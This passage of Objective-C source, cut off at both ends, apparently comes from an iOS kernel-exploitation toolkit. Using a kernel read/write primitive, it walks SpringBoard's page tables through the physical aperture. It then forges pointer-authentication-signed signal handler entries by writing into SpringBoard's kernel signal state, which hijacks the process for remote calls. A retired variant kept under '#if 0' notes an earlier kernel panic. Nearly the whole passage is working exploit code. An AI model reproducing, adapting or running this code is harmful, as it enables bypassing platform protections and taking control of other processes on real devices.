    }

    enum { RCPageShift = 14 };
    const uint64_t pageMask = (UINT64_C(1) << RCPageShift) - 1;
    /* 24A94425 uses 4K-aligned table descriptors even though user pages are
     * 16K.  Exact kernel instructions use AND #0xfffffffffffff000 (for
     * example 0xfffffe000ad0bbd4).  Clearing bits 12:13 produced the
     * retired 0xfffffdefff9b4c20 fault. */
    const uint64_t tableAddressMask = UINT64_C(0x0000fffffffff000);
    const unsigned levelShifts[] = {36, 25, 14};
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, passed = NO;
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t selfMap = 0, targetMap = 0;
    uint64_t selfPmap = 0, targetPmap = 0;
    uint64_t selfTTE = 0, targetTTE = 0;
    uint64_t selfTTEP = 0, targetTTEP = 0;
    uint64_t selfMin = 0, targetMin = 0;
    uint64_t selfMax = 0, targetMax = 0;
    uint64_t selfAttrRaw = 0, targetAttrRaw = 0;
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();
    BOOL deepWalk = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-pmap-alias-deep"];

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"exact pmap alias bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0 ||
        !RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) {
        if (!operationError) operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    char targetName[17] = {0};
    uint64_t selfTask = selfProc + o->proc_task;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"exact pmap target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(selfTask + o->task_map, &selfMap,
                       &operationError, @"exact pmap self map") ||
        !RCReadPointer(targetTask + o->task_map, &targetMap,
                       &operationError, @"exact pmap target map") ||
        !RCReadPointer(selfMap + o->vm_map_pmap, &selfPmap,
                       &operationError, @"exact pmap self object") ||
        !RCReadPointer(targetMap + o->vm_map_pmap, &targetPmap,
                       &operationError, @"exact pmap target object")) {
        if (!operationError) operationError = RCError(40,
            @"exact pmap target was not SpringBoard");
        goto cleanup;
    }
    if (selfPmap == targetPmap ||
        !RCRead64(selfPmap + o->pmap_tte, &selfTTE,
                  &operationError, @"exact pmap self tte") ||
        !RCRead64(targetPmap + o->pmap_tte, &targetTTE,
                  &operationError, @"exact pmap target tte") ||
        !RCRead64(selfPmap + o->pmap_ttep, &selfTTEP,
                  &operationError, @"exact pmap self ttep") ||
        !RCRead64(targetPmap + o->pmap_ttep, &targetTTEP,
                  &operationError, @"exact pmap target ttep") ||
        !RCRead64(selfPmap + o->pmap_min, &selfMin,
                  &operationError, @"exact pmap self min") ||
        !RCRead64(targetPmap + o->pmap_min, &targetMin,
                  &operationError, @"exact pmap target min") ||
        !RCRead64(selfPmap + o->pmap_max, &selfMax,
                  &operationError, @"exact pmap self max") ||
        !RCRead64(targetPmap + o->pmap_max, &targetMax,
                  &operationError, @"exact pmap target max") ||
        !RCRead64(selfPmap + o->pmap_pt_attr, &selfAttrRaw,
                  &operationError, @"exact pmap self attributes") ||
        !RCRead64(targetPmap + o->pmap_pt_attr, &targetAttrRaw,
                  &operationError, @"exact pmap target attributes")) {
        if (!operationError) operationError = RCError(176,
            @"exact pmap structure read failed");
        goto cleanup;
    }

    uint64_t selfAttr = RCPointerForAccess(selfAttrRaw);
    uint64_t targetAttr = RCPointerForAccess(targetAttrRaw);
    /* Page-table aliases live in the full sign-extended PAPT range
     * (observed as 0xfffffdf...), not the 42-bit tagged heap range used by
     * RCReadPointer.  They carry no PAC and must remain unmodified. */
    BOOL selfTTEIsPAPT = (selfTTE >> 48) == UINT64_C(0xffff);
    BOOL targetTTEIsPAPT = (targetTTE >> 48) == UINT64_C(0xffff);
    RCLog(logger,
        @"RC DUO PMAP_EXACT_SHAPE self_pmap=0x%016llx target_pmap=0x%016llx self_tte=0x%016llx target_tte=0x%016llx self_ttep=0x%016llx target_ttep=0x%016llx self_min=0x%016llx target_min=0x%016llx self_max=0x%016llx target_max=0x%016llx self_attr=0x%016llx target_attr=0x%016llx writes=0",
        selfPmap, targetPmap, selfTTE, targetTTE, selfTTEP, targetTTEP,
        selfMin, targetMin, selfMax, targetMax, selfAttr, targetAttr);
    BOOL shapeMatches = selfMin == targetMin && selfMax == targetMax &&
        selfMin < selfMax && selfMax >= UINT64_C(0x300000000) &&
        selfMax <= UINT64_C(0x1000000000000) &&
        selfTTEIsPAPT && targetTTEIsPAPT &&
        (selfTTE & UINT64_C(0x3f)) == 0 &&
        (targetTTE & UINT64_C(0x3f)) == 0 &&
        selfTTEP && targetTTEP &&
        (selfTTEP & UINT64_C(0x3f)) == 0 &&
        (targetTTEP & UINT64_C(0x3f)) == 0 &&
        selfTTEP < UINT64_C(0x0010000000000000) &&
        targetTTEP < UINT64_C(0x0010000000000000) &&
        RCIsKernelPointer(selfAttr) && selfAttr == targetAttr;
    if (!shapeMatches) {
        operationError = RCError(176,
            @"exact pmap structure validation failed");
        goto cleanup;
    }

    uint64_t selfDelta = selfTTE - selfTTEP;
    uint64_t targetDelta = targetTTE - targetTTEP;
    if (selfDelta != targetDelta ||
        (targetDelta >> 48) != UINT64_C(0xffff) ||
        (targetDelta & pageMask) != 0) {
        operationError = RCError(177, [NSString stringWithFormat:
            @"pmap PAPT delta mismatch self=0x%016llx target=0x%016llx",
            selfDelta, targetDelta]);
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    intptr_t localSlide = 0;
    uint32_t targetSlide = 0;
    uint64_t localGetpid =
        (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    if (!localGetpid ||
        !RCDyldSlideForAddress(getpidSymbol, &localSlide) ||
        localSlide < 0 || (uint64_t)localSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide,
                  &targetSlide, &operationError,
                  @"exact pmap target shared-cache slide")) {
        if (!operationError) operationError = RCError(178,
            @"exact pmap getpid resolution failed");
        goto cleanup;
    }
    uint64_t targetVA = localGetpid - (uint64_t)localSlide + targetSlide;
    if (!targetVA || targetVA > kDuoUserVAMask) {
        operationError = RCError(178,
            @"exact pmap target VA was invalid");
        goto cleanup;
    }

    uint64_t table = targetTTE;
    uint64_t entries[3] = {0};
    uint64_t entryAddresses[3] = {0};
    for (unsigned level = 0; level < 3; ++level) {
        uint64_t index = (targetVA >> levelShifts[level]) &
            (level == 0 ? UINT64_C(0x7) : UINT64_C(0x7ff));
        entryAddresses[level] = table + index * sizeof(uint64_t);
        if (!RCRead64(entryAddresses[level], &entries[level],
                      &operationError,
                      @"exact pmap translation entry")) goto cleanup;
        if ((entries[level] & 3) != 3) {
            operationError = RCError(179, [NSString stringWithFormat:
                @"exact pmap invalid L%u entry 0x%016llx",
                level + 1, entries[level]]);
            goto cleanup;
        }
        if (level < 2) {
            uint64_t nextPhysical = entries[level] & tableAddressMask;
            table = nextPhysical + targetDelta;
            if (!nextPhysical ||
                (table >> 48) != UINT64_C(0xffff) ||
                (table & UINT64_C(0xfff)) != 0) {
                operationError = RCError(179,
                    @"exact pmap child table was outside the PAPT");
                goto cleanup;
            }
            if (level == 0) {
                uint64_t retiredPhysical =
                    entries[level] & UINT64_C(0x0000ffffffffc000);
                uint64_t retiredAlias = retiredPhysical + targetDelta;
                RCLog(logger,
                    @"RC DUO PMAP_EXACT_ROOT l1e=0x%016llx corrected_pa=0x%016llx corrected_alias=0x%016llx retired_pa=0x%016llx retired_alias=0x%016llx differs=%d deep=%d writes=0",
                    entries[level], nextPhysical, table, retiredPhysical,
                    retiredAlias, nextPhysical != retiredPhysical, deepWalk);
                if (!deepWalk) {
                    passed = nextPhysical != retiredPhysical;
                    if (!passed) operationError = RCError(179,
                        @"root descriptor did not distinguish the corrected table mask");
                    goto cleanup;
                }
                if (nextPhysical == retiredPhysical) {
                    operationError = RCError(179,
                        @"deep walk refused the previously faulting child alias");
                    goto cleanup;
                }
            }
        }
    }

    if ((entries[2] & UINT64_C(0x3000)) != 0) {
        operationError = RCError(179,
            @"16K leaf descriptor had nonzero address bits 12:13");
        goto cleanup;
    }
    uint64_t targetPhysical = (entries[2] & tableAddressMask) |
        (targetVA & pageMask);
    uint64_t targetAlias = targetPhysical + targetDelta;
    uint8_t aliasBytes[16] = {0};
    uint8_t localBytes[16] = {0};
    memcpy(localBytes, getpidSymbol, sizeof(localBytes));
    if (!targetPhysical ||
        (targetAlias >> 48) != UINT64_C(0xffff) ||
        !RCRead(targetAlias, aliasBytes, sizeof(aliasBytes),
                &operationError, @"exact pmap target code")) goto cleanup;
    passed = memcmp(aliasBytes, localBytes, sizeof(aliasBytes)) == 0;
    RCLog(logger,
        @"RC DUO PMAP_EXACT result=%@ map_pmap=0x%x pmap_tte=0x%x pmap_ttep=0x%x pmap_attr=0x%x self_pmap=0x%016llx target_pmap=0x%016llx papt_delta=0x%016llx va=0x%016llx pa=0x%016llx alias=0x%016llx l1e=0x%016llx l2e=0x%016llx l3e=0x%016llx code_match=%d writes=0",
        passed ? @"PASS" : @"FAIL", o->vm_map_pmap, o->pmap_tte,
        o->pmap_ttep, o->pmap_pt_attr, selfPmap, targetPmap,
        targetDelta, targetVA, targetPhysical, targetAlias,
        entries[0], entries[1], entries[2], passed);
    if (!passed) operationError = RCError(180,
        @"exact pmap alias bytes did not match shared-cache code");

cleanup:
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                @"exact pmap alias bulk cleanup failed");
        }
    }
    RCLog(logger,
        @"RC DUO PMAP_EXACT_SUMMARY result=%@ elapsed_ms=%.3f writes=0 error=%@",
        passed ? @"PASS" : @"FAIL",
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        operationError.localizedDescription ?: @"none");
    if (!passed && error) *error = operationError ?: RCError(181,
        @"exact pmap alias probe failed");
    return passed;
#endif
}

BOOL krw_duo_pmap_alias_probe(krw_log_block_t logger, NSError **error) {
    return RCPmapAliasExactProbe(logger, error);
#if 0
    /*
     * Retired after the 2026-12-11 panic.  This code followed every
     * pointer-shaped vm_map field and could dereference an unrelated live
     * object.  Keep it excluded from the binary; vm_map->pmap is known to be
     * exactly +0x58 on 24A94425, but the physical-aperture path is no longer
     * part of the Gravity bootstrap.
     */
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(175,
            @"pmap alias probe requires exact Duo KRW");
        return NO;
    }
    enum {
        RCPmapScanBytes = 0x180,
        RCPageShift = 14,
    };
    const uint64_t pageMask = (UINT64_C(1) << RCPageShift) - 1;
    const uint64_t tableAddressMask = UINT64_C(0x0000ffffffffc000);
    const unsigned levelShifts[] = {36, 25, 14};
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, passed = NO;
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t selfMap = 0, targetMap = 0;
    uint64_t selectedSelfPmap = 0, selectedTargetPmap = 0;
    uint64_t selectedSelfTTE = 0, selectedTargetTTE = 0;
    uint64_t selectedSelfTTEP = 0, selectedTargetTTEP = 0;
    uint32_t selectedMapPmapOffset = UINT32_MAX;
    unsigned candidates = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"pmap alias bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0 ||
        !RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) {
        if (!operationError) operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"pmap alias target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(selfProc + o->proc_task + o->task_map, &selfMap,
                       &operationError, @"pmap alias self map") ||
        !RCReadPointer(targetProc + o->proc_task + o->task_map, &targetMap,
                       &operationError, @"pmap alias target map")) {
        if (!operationError) operationError = RCError(40,
            @"pmap alias target was not SpringBoard");
        goto cleanup;
    }

    for (uint32_t offset = 0; offset < RCPmapScanBytes; offset += 8) {
        uint64_t rawSelf = 0, rawTarget = 0;
        if (!RCRead64(selfMap + offset, &rawSelf, NULL,
                      @"pmap alias self map candidate") ||
            !RCRead64(targetMap + offset, &rawTarget, NULL,
                      @"pmap alias target map candidate")) {
            continue;
        }
        uint64_t selfPmap = RCPointerForAccess(rawSelf);
        uint64_t targetPmap = RCPointerForAccess(rawTarget);
        if (!RCIsKernelPointer(selfPmap) ||
            !RCIsKernelPointer(targetPmap) || selfPmap == targetPmap) {
            continue;
        }
        RCLog(logger,
            @"RC DUO PMAP map_pointer offset=0x%x self=0x%016llx target=0x%016llx",
            offset, selfPmap, targetPmap);
        uint64_t selfTTE = 0, targetTTE = 0;
        uint64_t selfTTEP = 0, targetTTEP = 0;
        uint64_t selfMin = 0, targetMin = 0;
        uint64_t selfMax = 0, targetMax = 0;
        uint64_t selfAttribute = 0, targetAttribute = 0;
        if (!RCReadPointer(selfPmap, &selfTTE, NULL,
                           @"pmap alias self tte") ||
            !RCReadPointer(targetPmap, &targetTTE, NULL,
                           @"pmap alias target tte") ||
            !RCRead64(selfPmap + 8, &selfTTEP, NULL,
                      @"pmap alias self ttep") ||
            !RCRead64(targetPmap + 8, &targetTTEP, NULL,
                      @"pmap alias target ttep") ||
            !RCRead64(selfPmap + 0x10, &selfMin, NULL,
                      @"pmap alias self min") ||
            !RCRead64(targetPmap + 0x10, &targetMin, NULL,
                      @"pmap alias target min") ||
            !RCRead64(selfPmap + 0x18, &selfMax, NULL,
                      @"pmap alias self max") ||
            !RCRead64(targetPmap + 0x18, &targetMax, NULL,
                      @"pmap alias target max") ||
            !RCRead64(selfPmap + 0x20, &selfAttribute, NULL,
                      @"pmap alias self attribute") ||
            !RCRead64(targetPmap + 0x20, &targetAttribute, NULL,
                      @"pmap alias target attribute")) {
            continue;
        }
        uint64_t selfAttributePointer = RCPointerForAccess(selfAttribute);
        uint64_t targetAttributePointer = RCPointerForAccess(targetAttribute);
        BOOL shapeMatches = selfMin == targetMin && selfMax == targetMax &&
            selfMin < selfMax && selfMax >= UINT64_C(0x300000000) &&
            selfMax <= UINT64_C(0x1000000000000) &&
            selfTTEP && targetTTEP &&
            (selfTTEP & UINT64_C(0xfff)) == 0 &&
            (targetTTEP & UINT64_C(0xfff)) == 0 &&
            selfTTEP < UINT64_C(0x0010000000000000) &&
            targetTTEP < UINT64_C(0x0010000000000000);
        RCLog(logger,
            @"RC DUO PMAP object_shape offset=0x%x self_tte=0x%016llx target_tte=0x%016llx self_ttep=0x%016llx target_ttep=0x%016llx self_min=0x%016llx target_min=0x%016llx self_max=0x%016llx target_max=0x%016llx self_attr=0x%016llx target_attr=0x%016llx match=%d",
            offset, selfTTE, targetTTE, selfTTEP, targetTTEP,
            selfMin, targetMin, selfMax, targetMax,
            selfAttributePointer, targetAttributePointer, shapeMatches);
        if (!shapeMatches) continue;
        ++candidates;
        selectedMapPmapOffset = offset;
        selectedSelfPmap = selfPmap;
        selectedTargetPmap = targetPmap;
        selectedSelfTTE = selfTTE;
        selectedTargetTTE = targetTTE;
        selectedSelfTTEP = selfTTEP;
        selectedTargetTTEP = targetTTEP;
        RCLog(logger,
            @"RC DUO PMAP candidate=0x%x self_pmap=0x%016llx target_pmap=0x%016llx self_tte=0x%016llx target_tte=0x%016llx self_ttep=0x%016llx target_ttep=0x%016llx min=0x%016llx max=0x%016llx",
            offset, selfPmap, targetPmap, selfTTE, targetTTE,
            selfTTEP, targetTTEP, selfMin, selfMax);
    }
    if (candidates != 1) {
        operationError = RCError(176, [NSString stringWithFormat:
            @"pmap layout discovery found %u candidates", candidates]);
        goto cleanup;
    }
    uint64_t selfDelta = selectedSelfTTE - selectedSelfTTEP;
    uint64_t targetDelta = selectedTargetTTE - selectedTargetTTEP;
    if (selfDelta != targetDelta || !RCIsKernelPointer(targetDelta)) {
        operationError = RCError(177, [NSString stringWithFormat:
            @"pmap PAPT delta mismatch self=0x%016llx target=0x%016llx",
            selfDelta, targetDelta]);
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    intptr_t localSlide = 0;
    uint32_t targetSlide = 0;
    uint64_t localGetpid =
        (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    if (!localGetpid ||
        !RCDyldSlideForAddress(getpidSymbol, &localSlide) ||
        localSlide < 0 || (uint64_t)localSlide > UINT32_MAX ||
        !RCRead32(targetProc + o->proc_task + o->task_shared_region_slide,
                  &targetSlide, &operationError,
                  @"pmap alias target shared-cache slide")) {
        if (!operationError) operationError = RCError(178,
            @"pmap alias getpid resolution failed");
        goto cleanup;
    }
    uint64_t targetVA = localGetpid - (uint64_t)localSlide + targetSlide;
    uint64_t table = selectedTargetTTE;
    uint64_t entries[3] = {0};
    uint64_t entryAddresses[3] = {0};
    for (unsigned level = 0; level < 3; ++level) {
        uint64_t index = (targetVA >> levelShifts[level]) &
            (level == 0 ? UINT64_C(0x7) : UINT64_C(0x7ff));
        entryAddresses[level] = table + index * sizeof(uint64_t);
        if (!RCRead64(entryAddresses[level], &entries[level],
                      &operationError,
                      @"pmap alias translation entry")) goto cleanup;
        if ((entries[level] & 3) != 3) {
            operationError = RCError(179, [NSString stringWithFormat:
                @"pmap alias invalid L%u entry 0x%016llx",
                level + 1, entries[level]]);
            goto cleanup;
        }
        if (level < 2) {
            uint64_t nextPhysical = entries[level] & tableAddressMask;
            table = nextPhysical + targetDelta;
            if (!RCIsKernelPointer(table)) {
                operationError = RCError(179,
                    @"pmap alias child table was not in the PAPT");
                goto cleanup;
            }
        }
    }
    uint64_t targetPhysical = (entries[2] & tableAddressMask) |
        (targetVA & pageMask);
    uint64_t targetAlias = targetPhysical + targetDelta;
    uint8_t aliasBytes[16] = {0};
    uint8_t localBytes[16] = {0};
    memcpy(localBytes, getpidSymbol, sizeof(localBytes));
    if (!RCRead(targetAlias, aliasBytes, sizeof(aliasBytes),
                &operationError, @"pmap alias target code")) goto cleanup;
    passed = memcmp(aliasBytes, localBytes, sizeof(aliasBytes)) == 0;
    RCLog(logger,
        @"RC DUO PMAP result=%@ map_pmap=0x%x pmap_tte=0x0 pmap_ttep=0x8 pmap_min=0x10 pmap_max=0x18 papt_delta=0x%016llx va=0x%016llx pa=0x%016llx alias=0x%016llx l1e=0x%016llx l2e=0x%016llx l3e=0x%016llx code_match=%d writes=0",
        passed ? @"PASS" : @"FAIL", selectedMapPmapOffset, targetDelta,
        targetVA, targetPhysical, targetAlias,
        entries[0], entries[1], entries[2], passed);
    if (!passed) operationError = RCError(180,
        @"pmap alias bytes did not match local shared-cache code");

cleanup:
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                @"pmap alias bulk cleanup failed");
        }
    }
    if (!passed && error) *error = operationError ?: RCError(181,
        @"pmap alias probe failed");
    return passed;
#endif
}

/*
 * A failed signal handler can make every cached proc/thread pointer stale.
 * The old park probe polled thread->machine.user_state after delivery; when
 * SpringBoard rejected the handler and restarted, that read crossed the
 * freed thread's new MTE tag and panicked the kernel.  This proof deliberately
 * has no target read after arming.  Before the first write it verifies the
 * live PACIA0 signal-pointer convention locally and forces the signer through
 * a stop/resume so the sampled target key is loaded by a context switch.
 */
BOOL krw_duo_signal_call_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(150,
            @"signal call probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 5,
        RCSignalDeliveryWindowSeconds = 12,
    };
    const int callSignal = SIGUSR2;
    const uint32_t callBit = UINT32_C(1) << (callSignal - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, localActionInstalled = NO;
    BOOL armed = NO, safeToRestore = NO, restored = NO, passed = NO;
    struct sigaction oldLocalAction = {0};
    RCDuoPACSigner signer;
    RCInitializePACSigner(&signer);
    BOOL signerPrepared = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t trampoline = 0, getpidPC = 0;
    uint64_t targetTrampoline = 0, targetGetpidPC = 0;
    intptr_t getpidSlide = 0, trampolineSlide = 0;
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t localHandler = 0, localCanonical = 0;
    uint64_t targetSignedLocal = 0, signedGetpid = 0;
    RCDuoProcBSDInfo initialIdentity = {0};
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal call bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    int initialIdentityError = 0;
    if (!RCReadProcessIdentity(targetPID, &initialIdentity,
                               &initialIdentityError) ||
        !RCProcessIdentityIsLiveSpringBoard(&initialIdentity, NULL)) {
        operationError = RCError(159, [NSString stringWithFormat:
            @"target PID was not live SpringBoard before arm: errno=%d status=%u flags=0x%x name=%@",
            initialIdentityError, initialIdentity.status,
            initialIdentity.flags, RCProcessIdentityName(&initialIdentity)]);
        goto cleanup;
    }
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal call target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal call target was not SpringBoard");
        goto cleanup;
    }
    if (!RCReadPointer(targetTask + o->task_threads, &targetThread,
                       &operationError, @"signal call first thread") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"signal call target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"signal call target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(151,
            @"signal call target keys were invalid");
        goto cleanup;
    }
    uint64_t targetSigacts = targetProc + o->proc_sigacts;

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(callSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal call local sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    uint64_t storedTrampoline = 0;
    if (!RCRead64(selfSigacts + callSignal * sizeof(uint64_t),
                  &localHandler, &operationError,
                  @"signal call local handler") ||
        !RCRead64(selfSigacts +
                      RCSignalTrampolineOffset +
                      callSignal * sizeof(uint64_t),
                  &storedTrampoline, &operationError,
                  @"signal call local trampoline")) goto cleanup;
    trampoline = storedTrampoline & kDuoUserVAMask;
    localCanonical =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    uint64_t expectedLocalHandler = RCLocalPACIA(localCanonical, 0);
    if (!trampoline || localHandler != expectedLocalHandler) {
        operationError = RCError(153,
            [NSString stringWithFormat:
                @"signal call local PACIA0 convention mismatch: stored=0x%016llx expected=0x%016llx trampoline=0x%016llx",
                localHandler, expectedLocalHandler, trampoline]);
        goto cleanup;
    }
    if (sigaction(callSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"signal call local sigaction restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    getpidPC = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    if (!getpidPC ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        !RCDyldSlideForAddress((const void *)(uintptr_t)trampoline,
                               &trampolineSlide) ||
        getpidSlide != trampolineSlide || getpidSlide < 0 ||
        (uint64_t)getpidSlide > UINT32_MAX) {
        operationError = RCError(154,
            @"signal call could not resolve one shared-cache slide");
        goto cleanup;
    }
    if (!RCRead32(selfTask + o->task_shared_region_slide,
                  &selfSharedCacheSlide, &operationError,
                  @"signal call self shared-cache slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide,
                  &targetSharedCacheSlide, &operationError,
                  @"signal call target shared-cache slide")) {
        goto cleanup;
    }
    if (selfSharedCacheSlide != (uint32_t)getpidSlide ||
        targetSharedCacheSlide == UINT32_MAX ||
        (targetSharedCacheSlide & 0x3fff) != 0) {
        operationError = RCError(154, [NSString stringWithFormat:
            @"shared-cache slide validation failed: dyld=0x%08llx self=0x%08x target=0x%08x",
            (uint64_t)getpidSlide, selfSharedCacheSlide,
            targetSharedCacheSlide]);
        goto cleanup;
    }
    targetGetpidPC = getpidPC - (uint64_t)getpidSlide +
        targetSharedCacheSlide;
    targetTrampoline = trampoline - (uint64_t)trampolineSlide +
        targetSharedCacheSlide;
    if (!targetGetpidPC || targetGetpidPC > kDuoUserVAMask ||
        !targetTrampoline || targetTrampoline > kDuoUserVAMask) {
        operationError = RCError(154,
            @"translated target shared-cache addresses were invalid");
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &signer, &operationError)) goto cleanup;
    signerPrepared = YES;
    if (!RCExecutePACSigner(&signer,
                            localCanonical, 0, targetGetpidPC, 0,
                            &targetSignedLocal, &signedGetpid,
                            &operationError)) goto cleanup;
    uint64_t locallySignedGetpid = RCLocalPACIA(targetGetpidPC, 0);
    if (signedGetpid == locallySignedGetpid) {
        operationError = RCError(155, [NSString stringWithFormat:
            @"target PAC signer retained the local key: local=0x%016llx target=0x%016llx",
            locallySignedGetpid, signedGetpid]);
        goto cleanup;
    }
    RCDestroyPACSigner(&signer);
    signerPrepared = NO;

    fieldAddress[0] = targetSigacts + callSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + RCSignalTrampolineOffset +
        callSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalCatchMaskOffset +
        (callSignal & ~1) * sizeof(uint32_t);
    fieldAddress[3] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[4] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"signal call field %u", index])) goto cleanup;
    }
    if (originalField[0] || originalField[1] ||
        (originalField[3] & ((uint64_t)callBit << 32)) != 0 ||
        ((uint32_t)originalField[4] & callBit) != 0) {
        operationError = RCError(156,
            @"SpringBoard SIGUSR2 state was not unused");
        goto cleanup;
    }
    armedField[0] = signedGetpid;
    armedField[1] = targetTrampoline;
    armedField[2] = originalField[2];
    if (callSignal & 1)
        armedField[2] &= UINT64_C(0x00000000ffffffff);
    else
        armedField[2] &= UINT64_C(0xffffffff00000000);
    armedField[3] = originalField[3] &
        ~((uint64_t)callBit << 32);
    armedField[4] = originalField[4] | callBit;

    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal call arm field %u", index])) {
            goto cleanup;
        }
        writtenFields = index + 1;
    }
    armed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_CALL armed=1 pid=%d signal=%d window_s=%d local_pacia0=1 target_key_distinct=1 local_slide=0x%08x target_slide=0x%08x handler=0x%016llx trampoline=0x%016llx",
        targetPID, callSignal, RCSignalDeliveryWindowSeconds,
        selfSharedCacheSlide, targetSharedCacheSlide, signedGetpid,
        targetTrampoline);

    /* Host sends SIGUSR2 during this window.  No target address is touched. */
    sleep(RCSignalDeliveryWindowSeconds);

    RCDuoProcBSDInfo finalIdentity = {0};
    int finalIdentityError = 0;
    BOOL finalIdentityRead = RCReadProcessIdentity(
        targetPID, &finalIdentity, &finalIdentityError);
    BOOL targetStillSame = finalIdentityRead &&
        RCProcessIdentityIsLiveSpringBoard(&finalIdentity,
